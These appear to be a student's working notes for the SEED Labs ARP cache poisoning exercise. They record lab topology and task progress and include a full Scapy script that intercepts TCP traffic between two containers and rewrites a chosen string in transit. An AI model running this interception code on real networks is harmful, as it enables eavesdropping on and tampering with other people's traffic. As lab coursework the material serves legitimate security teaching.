# SEED Labs: ARP Cache Poisoning Attack Lab

> **Document Source:** [Web_ARP_Attack.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/manuals/Web_ARP_Attack.pdf)  
> **Course/Lab Series:** SEED Labs (Prof. Wenliang Du)  
> **Target OS:** SEED Ubuntu 20.04 VM (credentials: `seed` / `dees`)  
> **VM Active Working Directory:** `~/.../Labsetup_APP_Cache` (or `~/Downloads/Labsetup_ARP_Cache/`)  
> **Output Directory:** [Web_ARP_Attack/](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/Web_ARP_Attack/)

---

## 1. Live Lab Status & Active Navigation

> [!IMPORTANT]
> ### [CURRENT BOOKMARK] Task 3: Live MITM on Netcat (Byte-for-Byte Stream Tampering)
> - **Last Verified Step:** Task 2 Step 4 (Live Telnet keystroke modification verified; typed keys replaced on-the-fly with `'Z'`, Server B executed `ZZ`, and Host M logged all tampered packets).
> - **Next Active Step:** Task 3 (Deploy `mitm_nc.py`, connect Netcat on TCP port 9090 between Host A and Host B, and tamper targeted string).
> - **Active Master Guide:** [ARP_Attack_Step_By_Step_Guide.md](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/Web_ARP_Attack/ARP_Attack_Step_By_Step_Guide.md)
> - **Execution Log:** [log.txt](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/Web_ARP_Attack/log.txt)

---

## 2. Verified Live Environment & Topology

| Role | Container Name | Container ID | IP Address | MAC Address | Access Command |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **Host A (Alice)** | `A-10.9.0.5` | `e9bfb83cc26b` | `10.9.0.5` | `02:42:0a:09:00:05` | `docksh e9bfb83cc26b` |
| **Host B (Bob)** | `B-10.9.0.6` | `373738c9e784` | `10.9.0.6` | `02:42:0a:09:00:06` | `docksh 373738c9e784` |
| **Host M (Mallory)** | `M-10.9.0.105` | `5844b50b9f15` | `10.9.0.105` | `02:42:0a:09:00:69` | `docksh 5844b50b9f15` |

- **Subnet:** `10.9.0.0/24`
- **Docker Host Gateway Bridge:** `br-d82a14c4711c` (`10.9.0.1/24`)
- **Shared Code Volume:** `./volumes` on VM is mounted to `/volumes` inside `M-10.9.0.105`.

---

## 3. Tasks Breakdown

| Task | Objective | Key Mechanics | Status |
| :--- | :--- | :--- | :--- |
| **Section 2** | Container Setup & Topology Verification | `dcbuild`, `dcup -d`, `dockps`, `ip address` | [PASSED] Verified |
| **Task 1.A** | ARP Cache Poisoning via Request | Send spoofed ARP Request (`op=1`) to poison Host A's cache. | [PASSED] Verified |
| **Task 1.B** | ARP Cache Poisoning via Reply | Test unsolicited ARP Reply (`op=2`) against existing vs. absent cache entries. | [PASSED] Verified |
| **Task 1.C** | ARP Cache Poisoning via Gratuitous ARP | Test broadcast Gratuitous ARP (`psrc == pdst`) across both cache states. | [PASSED] Verified |
| **Task 2 Step 1** | Continuous Dual Poisoning | Run a 5-second background daemon to lock both Host A and Host B onto Host M's MAC. | [PASSED] Verified |
| **Task 2 Step 2** | Testing with `ip_forward=0` | Verify packet blackholing (100% loss) when Host M refuses to route traffic. | [PASSED] Verified |
| **Task 2 Step 3** | Testing with `ip_forward=1` | Verify transparent forwarding through Host M, evidenced by `ttl=63`. | [PASSED] Verified |
| **Task 2 Step 4** | Live MITM on Telnet | Sniff and substitute live interactive keystrokes (`'s' -> 'Z'`) with BPF loop prevention. | [PASSED] Verified |
| **Task 3** | Live MITM on Netcat | Sniff and replace a targeted string with equal length to maintain TCP sequence alignment. | [CURRENT BOOKMARK] |

---

## 4. Quick Start: Active Session Reference (Task 3)

From the SEED Ubuntu VM terminal (inside active directory `~/.../Labsetup_APP_Cache`):

### Immediate Action (Task 3):

1. **On the VM Host (create `volumes/mitm_nc.py`):**
   ```bash
   cat << 'EOF' > volumes/mitm_nc.py
   #!/usr/bin/env python3
   import re
   from scapy.all import *

   IP_A = "10.9.0.5"
   MAC_A = "02:42:0a:09:00:05"
   IP_B = "10.9.0.6"
   MAC_B = "02:42:0a:09:00:06"

   TARGET_NAME = "Shalin"
   REPLACEMENT = "A" * len(TARGET_NAME)

   print(f"[*] Targeting '{TARGET_NAME}' ({len(TARGET_NAME)} bytes) -> '{REPLACEMENT}'")

   def spoof_pkt(pkt):
       if not (pkt.haslayer(IP) and pkt.haslayer(TCP)):
           return

       if pkt[IP].src == IP_A and pkt[IP].dst == IP_B:
           newpkt = IP(bytes(pkt[IP]))
           del(newpkt.chksum)
           del(newpkt[TCP].payload)
           del(newpkt[TCP].chksum)

           if pkt[TCP].payload:
               data = pkt[TCP].payload.load
               try:
                   text = data.decode('utf-8', errors='ignore')
                   if re.search(re.escape(TARGET_NAME), text, re.IGNORECASE):
                       newtext = re.sub(re.escape(TARGET_NAME), REPLACEMENT, text, flags=re.IGNORECASE)
                       newdata = newtext.encode('utf-8')
                       print(f"\n[!] Replaced: {text.strip()} -> {newtext.strip()}")
                   else:
                       newdata = data
               except Exception:
                   newdata = data
               send(newpkt/newdata, verbose=False)
           else:
               send(newpkt, verbose=False)

       elif pkt[IP].src == IP_B and pkt[IP].dst == IP_A:
           newpkt = IP(bytes(pkt[IP]))
           del(newpkt.chksum)
           del(newpkt[TCP].chksum)
           send(newpkt, verbose=False)

   f = f"tcp and (ether src {MAC_A} or ether src {MAC_B})"
   sniff(iface='eth0', filter=f, prn=spoof_pkt)
   EOF
   chmod +x volumes/mitm_nc.py
   ```

2. **Terminal 3 (Host B — `373738c9e784`):**
   Start Netcat listener on TCP port 9090:
   ```bash
   nc -lp 9090
   ```

3. **Terminal 2 (Host M — `5844b50b9f15`):**
   Stop previous script (`Ctrl + C`), then execute the Netcat MITM interceptor:
   ```bash
   python3 /volumes/mitm_nc.py
   ```

4. **Terminal 1 (Host A — `e9bfb83cc26b`):**
   Exit previous Telnet session (`exit`), then connect to Netcat:
   ```bash
   nc 10.9.0.6 9090
   ```
   Type messages containing your name:
   ```text
   Hello Shalin
   ```
   *Expected:* Host B receives `Hello AAAAAA`, Host M logs substitution.

---

## 5. Primary Laboratory Guide

For complete, step-by-step instructions, Scapy Python scripts, command flag breakdowns, expected terminal outputs, and theoretical explanations, refer to:

- **[ARP_Attack_Step_By_Step_Guide.md](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/Web_ARP_Attack/ARP_Attack_Step_By_Step_Guide.md)**
